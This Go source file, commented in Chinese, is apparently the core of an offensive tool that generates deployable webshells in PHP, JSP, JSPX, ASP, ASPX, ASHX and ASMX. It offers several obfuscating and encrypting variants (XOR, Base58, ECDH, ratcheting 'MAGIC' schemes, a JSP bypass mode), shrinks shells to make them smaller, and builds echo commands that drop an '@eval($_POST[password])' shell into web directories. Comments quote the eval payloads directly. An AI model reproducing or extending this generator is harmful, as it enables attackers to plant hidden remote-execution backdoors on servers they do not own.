// Package generator 是 Webshell 生成器业务（对等 GUI WebshellGenerator + PhpEncryptor 客户端模板 + web
// WebshellGeneratorController）：按语言/加密方式生成可部署的 webshell 源码，支持下载/上传/直接连接（API 层）。
//
// 覆盖矩阵（生成与连接共用同一份 supportedEncrypts，禁止两边各写一套）：
//   - PHP ：EVAL（$_POST 密码 eval）/ INPUT_EVAL（php://input）/ Base58 / ASCII / XOR / ECDH / ECDH_XOR / MAGIC / MAGIC_XOR
//   - JSP ：EVAL / Base58 / ASCII / XOR / ECDH（含 Bypass）/ ECDH_XOR / MAGIC / MAGIC_XOR，
//     全部走 ASEX 预编译执行器（客户端零编译、目标机零编译、不落缓存）
//   - JSPX：JSP 的 XML 文档写法（.jspx），协议与 JSP 完全一致：
//     EVAL / Base58 / ASCII / XOR / ECDH / MAGIC / MAGIC_XOR + Exec，
//     建卡时按 JSP 归一（FamilyLang）
//   - ASP ：EVAL / Base58 / ASCII / XOR / ECDH / ECDH_XOR / MAGIC / MAGIC_XOR
//   - ASPX：EVAL / Base58 / ASCII / XOR / Exec / ECDH / ECDH_XOR / MAGIC / MAGIC_XOR
//   - ASHX / ASMX：EVAL / Base58 / ASCII / XOR / Exec / MAGIC / MAGIC_XOR
//     （ASHX/ASMX 的 ECDH 模板上游为 0 字节且隧道驱动未适配，故不提供，绝不静默回落）
package generator

import (
	"encoding/base64"
	"fmt"
	"strings"
)

func ecdhB64(b []byte) string { return base64.StdEncoding.EncodeToString(b) }

// ---- 语言 ----

// Lang 是 webshell 语言。
type Lang string

const (
	LangPHP  Lang = "PHP"
	LangJSP  Lang = "JSP"
	LangJSPX Lang = "JSPX"
	LangASP  Lang = "ASP"
	LangASPX Lang = "ASPX"
	LangASHX Lang = "ASHX"
	LangASMX Lang = "ASMX"
)

type langMeta struct {
	Display string
	Lower   string
	Ext     string
}

var langMetas = map[Lang]langMeta{
	LangPHP:  {"PHP", "php", ".php"},
	LangJSP:  {"JSP", "jsp", ".jsp"},
	LangJSPX: {"JSPX", "jspx", ".jspx"},
	LangASP:  {"ASP", "asp", ".asp"},
	LangASPX: {"ASPX", "aspx", ".aspx"},
	LangASHX: {"ASHX", "ashx", ".ashx"},
	LangASMX: {"ASMX", "asmx", ".asmx"},
}

// AllLangs 返回全部语言（顺序与 Java 枚举一致）。
func AllLangs() []Lang {
	return []Lang{LangPHP, LangJSP, LangJSPX, LangASP, LangASPX, LangASHX, LangASMX}
}

// FamilyLang 把生成语言归一到运行时协议族：JSPX 是 JSP 的 XML 文档写法，
// 请求/响应协议（defineClass 字节码加载器）与 JSP 完全一致，建卡一律按 JSP 处理。
func FamilyLang(l Lang) Lang {
	if l == LangJSPX {
		return LangJSP
	}
	return l
}

// ParseLang 解析语言名（大小写不敏感）。
func ParseLang(v string) (Lang, error) {
	l := Lang(strings.ToUpper(strings.TrimSpace(v)))
	if v == "" {
		return "", fmt.Errorf("lang 不能为空")
	}
	if _, ok := langMetas[l]; !ok {
		return "", fmt.Errorf("不支持的语言: %s", v)
	}
	return l, nil
}

// ---- 加密方式 ----

// Encrypt 是 webshell 加密方式。
type Encrypt string

const (
	EncNoneEval Encrypt = "NONE_EVAL"
	// EncEval 是 PHP 的「$_POST 密码 eval」最简壳：@eval($_POST[password])。
	// 其它语言仍然是无传参最简壳（PHP 除外）。
	EncEval Encrypt = "EVAL"
	// EncInputEval 是 PHP 的「php://input eval」壳：@eval(file_get_contents('php://input'))。
	EncInputEval Encrypt = "INPUT_EVAL"
	EncBase64    Encrypt = "BASE64"
	EncRot13     Encrypt = "ROT13"
	EncBase58    Encrypt = "BASE58"
	EncAscii     Encrypt = "ASCII"
	EncHex       Encrypt = "HEX"
	EncXOR       Encrypt = "XOR"
	EncECDH      Encrypt = "ECDH"
	// EncECDHXOR 是 ECDH 的“openssl 可选”变体：没有 openssl 时用 HMAC-XOR（仅 PHP）。
	EncECDHXOR Encrypt = "ECDH_XOR"
	EncMagic   Encrypt = "MAGIC"
	// EncMagicXor 是 MAGIC 的轻量后继：一次性 DH 换根 + 棘轮，HMAC 密钥流替代 AES。
	EncMagicXor Encrypt = "MAGIC_XOR"
	// EncJSPExec 是 JSP 预编译执行器池：引擎/op 类构建期编译，目标端零编译。
	EncJSPExec Encrypt = "JSP_EXEC"
)

var encDisplay = map[Encrypt]string{
	EncEval:      "eval",
	EncInputEval: "input_eval",
	EncBase64:    "Base64",
	EncRot13:     "ROT13",
	EncBase58:    "Base58",
	EncAscii:     "ASCII",
	EncHex:       "HEX",
	EncXOR:       "XOR",
	EncECDH:      "ECDH",
	EncECDHXOR:   "ECDH_XOR",
	EncMagic:     "MAGIC",
	EncMagicXor:  "MAGIC_XOR",
	EncJSPExec:   "Exec",
}

// ParseEncrypt 解析加密方式（空 = EVAL）。
// NONE_EVAL 是模板内部的哨兵值，不是对外可生成的加密方式。
func ParseEncrypt(v string) (Encrypt, error) {
	if strings.TrimSpace(v) == "" {
		return EncEval, nil
	}
	e := Encrypt(strings.ToUpper(strings.TrimSpace(v)))
	// 旧名称兼容：none_eval 在非 PHP 语言里仍是原来的无传参最简壳（EVAL）。
	// PHP 的历史 none_eval 是 php://input，调用方应使用 ParseEncryptForLang。
	if e == EncNoneEval {
		return EncEval, nil
	}
	// 旧名称兼容：MAGIC2 已统一更名为 MAGIC_XOR（线格式未变），老卡片/老请求仍可解析。
	if e == "MAGIC2" {
		return EncMagicXor, nil
	}
	if _, ok := encDisplay[e]; !ok {
		return "", fmt.Errorf("不支持的加密方式: %s", v)
	}
	return e, nil
}

// ParseEncryptForLang 在 ParseEncrypt 的基础上处理语言相关的历史别名：
// PHP 的 none_eval 实际是 php://input 壳，归一到 INPUT_EVAL。
func ParseEncryptForLang(lang Lang, v string) (Encrypt, error) {
	if lang == LangPHP && strings.EqualFold(strings.TrimSpace(v), "none_eval") {
		return EncInputEval, nil
	}
	return ParseEncrypt(v)
}

// Combination 是 /options 返回的一行组合。
type Combination struct {
	Lang           Lang    `json:"lang"`
	LangDisplay    string  `json:"langDisplay"`
	Encrypt        Encrypt `json:"encrypt"`
	EncryptDisplay string  `json:"encryptDisplay"`
	Ext            string  `json:"ext"`
}

// supportedEncrypts 是唯一真源：/options 的展示、Generate 的校验、连接侧的
// 编码器注册都以它为准。新增组合时必须同时补齐生成模板与连接编码器。
// 例外：ASP Base64 已下架生成（不在本矩阵），encryptor 注册表中仍保留
// 其 codec 仅为已部署壳的连接兼容，不出现在可选列表中。
var supportedEncrypts = map[Lang][]Encrypt{
	LangPHP: {
		EncEval, EncInputEval, EncBase58, EncAscii, EncXOR, EncECDH, EncECDHXOR, EncMagic, EncMagicXor,
	},
	LangJSP: {
		EncEval, EncBase58, EncAscii, EncXOR, EncECDH, EncECDHXOR, EncMagic, EncMagicXor,
	},
	LangJSPX: {
		EncEval, EncBase58, EncAscii, EncXOR, EncECDH, EncECDHXOR, EncMagic, EncMagicXor, EncJSPExec,
	},
	LangASP: {
		EncEval, EncBase58, EncAscii, EncXOR, EncECDH, EncECDHXOR, EncMagic, EncMagicXor,
	},
	LangASPX: {
		EncEval, EncBase58, EncAscii, EncXOR, EncECDH, EncECDHXOR, EncMagic, EncMagicXor,
	},
	LangASHX: {
		EncEval, EncBase58, EncAscii, EncXOR, EncMagic, EncMagicXor,
	},
	LangASMX: {
		EncEval, EncBase58, EncAscii, EncXOR, EncMagic, EncMagicXor,
	},
}

func encryptsFor(lang Lang) []Encrypt {
	return append([]Encrypt(nil), supportedEncrypts[lang]...)
}

// Supports 判断某语言是否真的能生成并连接该加密方式。
// 生成入口与建卡入口都必须先过这里，避免"下拉框能选、生成却回落"的假能力。
func Supports(lang Lang, enc Encrypt) bool {
	for _, e := range supportedEncrypts[lang] {
		if e == enc {
			return true
		}
	}
	return false
}

// Combinations 返回语言 × 加密方式组合（每个语言以 supportedEncrypts 为准）。
func Combinations() []Combination {
	var out []Combination
	for _, l := range AllLangs() {
		m := langMetas[l]
		for _, e := range encryptsFor(l) {
			out = append(out, Combination{
				Lang: l, LangDisplay: m.Display,
				Encrypt: e, EncryptDisplay: encDisplay[e], Ext: m.Ext,
			})
		}
	}
	return out
}

// ---- 生成 ----

// Params 是生成参数。
type Params struct {
	Lang    Lang
	Encrypt Encrypt
	// Password 仅 PHP 的 EVAL 生效（默认 aspartame）：生成的壳读取 $_POST[password]。
	Password      string
	XorPassword   string // 仅 XOR 生效（默认 Aspartame）
	HMACKeyBase64 string // ECDH/MAGIC 可选：为空则随机生成；传入时必须 32 字节 base64
	Bypass        bool   // JSP ECDH Bypass 变体（仅网页面板可选项）
	// MagicRootPath 仅 ASP/MAGIC 使用：部署副文件（链根）的路径。为空时生成一个
	// 相对路径（与 shell 同目录），用户可以改成服务器上的实际路径。
	MagicRootPath string
	// X25519Impl 仅 PHP 的 ECDH/ECDH_XOR 生效：生成时选目标 PHP 版本段的
	// X25519 协商核心。"sodium"（默认，PHP>=7.2，代码最小）/ "ladder"（纯 PHP 梯子）。
	X25519Impl string
	// JvmImpl 仅 JSP/JSPX 的 ECDH/MAGIC/MAGIC_XOR 生效：生成时选目标 Java 版本段的核心。
	// "java8"（默认，标准库 Base64/GCM）/ "legacy"（手写兼容核心）。
	JvmImpl string
}

// Result 是生成结果（JSON 形状与 web generateResult 对齐）。
type Result struct {
	Code           string  `json:"code"`
	Lang           Lang    `json:"lang"`
	LangDisplay    string  `json:"langDisplay"`
	Encrypt        Encrypt `json:"encrypt"`
	EncryptDisplay string  `json:"encryptDisplay"`
	Ext            string  `json:"ext"`
	Filename       string  `json:"filename"`
	HMACKeyBase64  string  `json:"hmacKeyBase64,omitempty"`
	// X25519Impl 记录本次生成注入的协商核心（sodium/ladder），仅 PHP ECDH/ECDH_XOR。
	X25519Impl string `json:"x25519Impl,omitempty"`
	// JvmImpl 记录本次生成注入的 JVM 核心（java8/legacy），仅 JSP/JSPX 隧道壳。
	JvmImpl string `json:"jvmImpl,omitempty"`

	// MAGIC v3 元数据：仅 PHP/JSP 分支做有限域 DH 需要 magicPrimeHex（p 是公开参数）；
	// ASP（X25519）与 C# 三兄弟（CNG P-256）均不需要 prime/root，
	// MagicRootHex/MagicRootPath 仅保留字段兼容旧卡，生成结果恒为空。
	MagicPrimeHex string `json:"magicPrimeHex,omitempty"`
	MagicRootHex  string `json:"magicRootHex,omitempty"`
	MagicRootPath string `json:"magicRootPath,omitempty"`

	// EVAL 附带的一行部署命令：把同款最简 eval shell 分别写到
	// Linux / Windows 的常见 Web 目录（路径可在 UI 里直接改）。
	// 其它加密方式留空——按需求只需要最简 eval 版本的 echo 命令。
	DeployLinux   string `json:"deployLinux,omitempty"`
	DeployWindows string `json:"deployWindows,omitempty"`
	DeployPath    string `json:"deployPathLinux,omitempty"`
	DeployWinPath string `json:"deployPathWindows,omitempty"`
}

// Generate 生成 webshell 源码。
func Generate(p Params) (*Result, error) {
	meta, ok := langMetas[p.Lang]
	if !ok {
		return nil, fmt.Errorf("不支持的语言: %s", p.Lang)
	}
	display, ok := encDisplay[p.Encrypt]
	if !ok {
		return nil, fmt.Errorf("不支持的加密方式: %s", p.Encrypt)
	}
	if !Supports(p.Lang, p.Encrypt) {
		return nil, fmt.Errorf("%s 不支持加密方式 %s（可生成/可连接的组合见 /api/webshell/options）", p.Lang, display)
	}

	var code, hmacKey string
	var resMagicPrime, resMagicRoot, resMagicPath string
	var resX25519Impl string
	var resJvmImpl string
	var err error
	jvmImpl := ""
	if (p.Lang == LangJSP || p.Lang == LangJSPX) && (p.Encrypt == EncECDH || p.Encrypt == EncECDHXOR || p.Encrypt == EncMagic || p.Encrypt == EncMagicXor) {
		jvmImpl, err = normalizeJvmImpl(p.JvmImpl)
		if err != nil {
			return nil, err
		}
		resJvmImpl = jvmImpl
	}
	switch p.Encrypt {
	case EncECDH:
		impl := ""
		if p.Lang == LangPHP {
			impl, err = normalizeX25519Impl(p.X25519Impl)
			if err != nil {
				return nil, err
			}
			resX25519Impl = impl
		}
		key := strings.TrimSpace(p.HMACKeyBase64)
		if key == "" || p.Bypass {
			code, key, err = ecdhBundle(p.Lang, p.Bypass, impl, jvmImpl, "gcm")
		} else {
			if verr := validateHmacKey(key); verr != nil {
				return nil, verr
			}
			code, err = ecdhWithKey(p.Lang, key, impl, jvmImpl, "gcm")
		}
		hmacKey = key
	case EncECDHXOR:
		// PHP：模板内 GCM/XOR 由生成时 X25519 核心选择决定（openssl 可选）；
		// JSP/JSPX/ASP/ASPX：数据面直接注入 XOR 片段（diag CIPHER=xor）。
		key := strings.TrimSpace(p.HMACKeyBase64)
		if key == "" {
			key, err = randomKeyB64()
			if err != nil {
				return nil, err
			}
		} else if verr := validateHmacKey(key); verr != nil {
			return nil, verr
		}
		switch p.Lang {
		case LangPHP:
			var impl string
			impl, err = normalizeX25519Impl(p.X25519Impl)
			if err != nil {
				return nil, err
			}
			resX25519Impl = impl
			code, err = ecdhXORPHP(key, impl)
		case LangJSP:
			code, err = ecdhJSP(key, jvmImpl, "xor")
		case LangJSPX:
			code, err = ecdhJSPX(key, jvmImpl, "xor")
		case LangASP:
			code, err = ecdhASP(key, "xor")
		case LangASPX:
			code, err = ecdhASPX(key, "xor")
		default:
			return nil, fmt.Errorf("ECDH_XOR 仅支持 PHP/JSP/JSPX/ASP/ASPX")
		}
		if err != nil {
			return nil, err
		}
		hmacKey = key
	case EncMagic:
		key := strings.TrimSpace(p.HMACKeyBase64)
		if key == "" {
			key, err = randomKeyB64()
			if err != nil {
				return nil, err
			}
		} else if verr := validateHmacKey(key); verr != nil {
			return nil, verr
		}
		var primeHex, rootHex, rootPath string
		code, primeHex, rootHex, rootPath, err = magicBundle(p.Lang, key, p.MagicRootPath, jvmImpl)
		if err != nil {
			return nil, err
		}
		hmacKey = key
		resMagicPrime, resMagicRoot, resMagicPath = primeHex, rootHex, rootPath
	case EncMagicXor:
		key := strings.TrimSpace(p.HMACKeyBase64)
		if key == "" {
			key, err = randomKeyB64()
			if err != nil {
				return nil, err
			}
		} else if verr := validateHmacKey(key); verr != nil {
			return nil, verr
		}
		var primeHex, rootHex, rootPath string
		code, primeHex, rootHex, rootPath, err = magicxorBundle(p.Lang, key, p.MagicRootPath, jvmImpl)
		if err != nil {
			return nil, err
		}
		hmacKey = key
		resMagicPrime, resMagicRoot, resMagicPath = primeHex, rootHex, rootPath
	case EncEval:
		// PHP 的 EVAL 是「$_POST 密码 eval」；其它语言仍然是无传参最简壳：
		// JSP/JSPX ASEX 加载器（body = 原始薄容器）、ASP 直 Execute。
		if p.Lang == LangPHP {
			code, err = generateStatic(p.Lang, EncEval, p.XorPassword, p.Password)
		} else {
			code, err = generateStatic(p.Lang, EncNoneEval, p.XorPassword, p.Password)
		}
	case EncInputEval:
		// INPUT_EVAL 只用于 PHP：body = 原始 PHP 源码，服务端 eval(php://input)。
		if p.Lang != LangPHP {
			return nil, fmt.Errorf("input_eval 仅支持 PHP")
		}
		code, err = generateStatic(p.Lang, EncInputEval, p.XorPassword, p.Password)
	case EncJSPExec:
		switch p.Lang {
		case LangJSP:
			code, err = jspExecShell()
		case LangJSPX:
			code, err = jspxExecShell()
		default:
			return nil, fmt.Errorf("Exec 执行器模式仅支持 JSP/JSPX")
		}
	default:
		code, err = generateStatic(p.Lang, p.Encrypt, p.XorPassword, p.Password)
	}
	if err != nil {
		return nil, err
	}
	if strings.TrimSpace(code) == "" {
		return nil, fmt.Errorf("生成结果为空，模板可能缺失")
	}
	// 隧道壳生成时压缩：删除全部注释与多余空白（只动文本、不动逻辑），部署的壳更小。
	if shouldMinifyShell(p.Lang, p.Encrypt) {
		code = minifyShellCode(p.Lang, code)
	}
	filename := "shell_" + meta.Lower + "_" + strings.ToLower(display) + meta.Ext
	if p.Encrypt == EncEval && p.Lang == LangPHP {
		filename = "eval.php"
	}
	res := &Result{
		Code:           code,
		Lang:           p.Lang,
		LangDisplay:    meta.Display,
		Encrypt:        p.Encrypt,
		EncryptDisplay: display,
		Ext:            meta.Ext,
		Filename:       filename,
		HMACKeyBase64:  hmacKey,
		X25519Impl:     resX25519Impl,
		JvmImpl:        resJvmImpl,
		MagicPrimeHex:  resMagicPrime,
		MagicRootHex:   resMagicRoot,
		MagicRootPath:  resMagicPath,
	}
	if p.Encrypt == EncEval {
		res.DeployLinux, res.DeployWindows, res.DeployPath, res.DeployWinPath = evalDeployCommands(p.Lang, res.Filename, p.Password)
	}
	return res, nil
}

// generateStatic 生成非 ECDH/MAGIC 的静态模板（PHP/JSP/ASP 按 enc 派发；C# 三兄弟按 enc 选解码片段）。
func generateStatic(lang Lang, enc Encrypt, xorPassword, password string) (string, error) {
	switch lang {
	case LangPHP:
		return phpGenerate(enc, xorPassword, password)
	case LangJSP:
		return jspGenerate(enc, xorPassword)
	case LangJSPX:
		return jspxGenerate(enc, xorPassword)
	case LangASP:
		return aspGenerate(enc, xorPassword)
	case LangASPX, LangASMX, LangASHX:
		return dotnetStaticShell(lang, enc, xorPassword)
	default:
		return "", fmt.Errorf("unsupported lang: %s", lang)
	}
}

// ---- ECDH / MAGIC bundle ----

// ecdhBundle 生成随机密钥的 ECDH shell。
func ecdhBundle(lang Lang, bypass bool, impl, jvmImpl, dataPlane string) (code, keyB64 string, err error) {
	keyB64, err = randomKeyB64()
	if err != nil {
		return "", "", err
	}
	if bypass {
		if lang != LangJSP {
			return "", "", fmt.Errorf("ECDH Bypass 仅支持 JSP")
		}
		code, err = ecdhJSPBypass(keyB64, jvmImpl, dataPlane)
		if err != nil {
			return "", "", err
		}
		return code, keyB64, nil
	}
	code, err = ecdhWithKey(lang, keyB64, impl, jvmImpl, dataPlane)
	if err != nil {
		return "", "", err
	}
	return code, keyB64, nil
}

func ecdhWithKey(lang Lang, keyB64 string, impl, jvmImpl, dataPlane string) (string, error) {
	switch lang {
	case LangPHP:
		return ecdhPHP(keyB64, impl)
	case LangJSP:
		return ecdhJSP(keyB64, jvmImpl, dataPlane)
	case LangJSPX:
		return ecdhJSPX(keyB64, jvmImpl, dataPlane)
	case LangASPX:
		return ecdhASPX(keyB64, dataPlane)
	case LangASP:
		return ecdhASP(keyB64, dataPlane)
	default:
		return "", fmt.Errorf("ECDH 暂不支持 %s (当前支持 PHP/JSP/JSPX/ASPX/ASP 的 ECDH shell 模板)", lang)
	}
}

// magicBundle 生成 MAGIC v3 shell。
//
// PHP/JSP：随机素数 + 密钥，返回 primeHex（客户端做一次性 DH 需要 p）。
// ASP：X25519 换根（曲线固定、公钥 32 字节）。
// ASPX/ASHX/ASMX：CNG P-256 换根（曲线固定、公钥 65 字节），不再依赖
// System.Numerics 的 BigInteger，有限域 DH 也不再使用。
// 后两者都不生成素数/链根——壳里只嵌 KEY（认证/混合），因此 Result 的
// primeHex/rootHex/rootPathOut 对它们恒为空。
func magicBundle(lang Lang, keyB64, rootPath, jvmImpl string) (code, primeHex, rootHex, rootPathOut string, err error) {
	if lang == LangASP || lang == LangASPX || lang == LangASHX || lang == LangASMX {
		code, err = magicTemplate(lang, keyB64, "", "", "", "", jvmImpl, "")
		if err != nil {
			return "", "", "", "", err
		}
		return code, "", "", "", nil
	}

	primeHex, primeDec, err := randomMagicPrimeBits(magicPrimeBitsFor(lang))
	if err != nil {
		return "", "", "", "", err
	}
	dirWord, fileWord, err := pathWordsFor(lang)
	if err != nil {
		return "", "", "", "", err
	}
	code, err = magicTemplate(lang, keyB64, primeDec, "", dirWord, fileWord, jvmImpl, "")
	if err != nil {
		return "", "", "", "", err
	}
	return code, primeHex, "", "", nil
}

// pathWordsFor 只为 PHP 生成落盘目录/文件名（其它语言状态在内存）。
func pathWordsFor(lang Lang) (dirWord, fileWord string, err error) {
	if lang != LangPHP {
		return "", "", nil
	}
	if dirWord, err = randomPathWord(); err != nil {
		return "", "", err
	}
	if fileWord, err = randomPathWord(); err != nil {
		return "", "", err
	}
	return dirWord, fileWord, nil
}

// magicxorBundle 生成 MAGIC_XOR shell。
//
// PHP/JSP：随机素数 + 密钥，返回 primeHex（客户端做一次性 DH 需要 p）。
// ASP：X25519 换根（曲线固定、公钥 32 字节）。
// ASPX/ASHX/ASMX：CNG P-256 换根（曲线固定、公钥 65 字节），不再依赖
// System.Numerics 的 BigInteger，有限域 DH 也不再使用。
// 后两者都不生成素数/链根——壳里只嵌 KEY（认证/混合），因此 Result 的
// primeHex/rootHex/rootPathOut 对它们恒为空。
func magicxorBundle(lang Lang, keyB64, rootPath, jvmImpl string) (code, primeHex, rootHex, rootPathOut string, err error) {
	if lang == LangASP || lang == LangASPX || lang == LangASHX || lang == LangASMX {
		code, err = magicxorTemplate(lang, keyB64, "", "", "", "", jvmImpl, "")
		if err != nil {
			return "", "", "", "", err
		}
		return code, "", "", "", nil
	}

	primeHex, primeDec, err := randomMagicPrimeBits(magicPrimeBitsFor(lang))
	if err != nil {
		return "", "", "", "", err
	}
	dirWord, fileWord, err := pathWordsFor(lang)
	if err != nil {
		return "", "", "", "", err
	}
	code, err = magicxorTemplate(lang, keyB64, primeDec, "", dirWord, fileWord, jvmImpl, "")
	if err != nil {
		return "", "", "", "", err
	}
	return code, primeHex, "", "", nil
}

// validateHmacKey 校验 32 字节 base64（否则生成的 shell 只会 500 BAD_HMAC_KEY）。
func validateHmacKey(key string) error {
	raw, err := base64.StdEncoding.DecodeString(key)
	if err != nil {
		return fmt.Errorf("ECDH/MAGIC 密钥不是合法 base64: %v", err)
	}
	if len(raw) != 32 {
		return fmt.Errorf("ECDH/MAGIC 密钥必须是 32 字节(base64 长度 44), 当前解出 %d 字节", len(raw))
	}
	return nil
}
